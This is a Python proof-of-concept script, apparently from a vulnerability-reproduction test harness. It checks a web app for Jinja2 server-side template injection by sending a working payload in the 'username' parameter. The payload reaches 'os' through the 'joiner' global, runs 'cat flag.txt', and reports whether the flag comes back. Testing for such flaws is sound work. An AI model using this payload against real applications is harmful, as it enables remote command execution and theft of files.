"""SSTI variant: the ``{% ... %}`` statement form, a third root gadget.

Uses a ``{% set %}`` statement (not a ``{{ }}`` expression) and reaches ``os``
through yet another Jinja global, ``joiner``, with a relative flag path. This
exercises the statement tag form of the injection. Same contract as
``poc_target.py``; never prints the flag.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")
payload = ('{% set out = joiner.__init__.__globals__.os.popen("cat flag.txt").read() %}'
           "{{ out }}")
url = f"{base}/?" + urllib.parse.urlencode({"username": payload})

try:
    try:
        body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:  # a 4xx/5xx rejection still carries a body: no flag in it = blocked
        body = exc.read().decode("utf-8", "replace")
except Exception:  # the app did not answer (connection refused / reset / timeout)
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
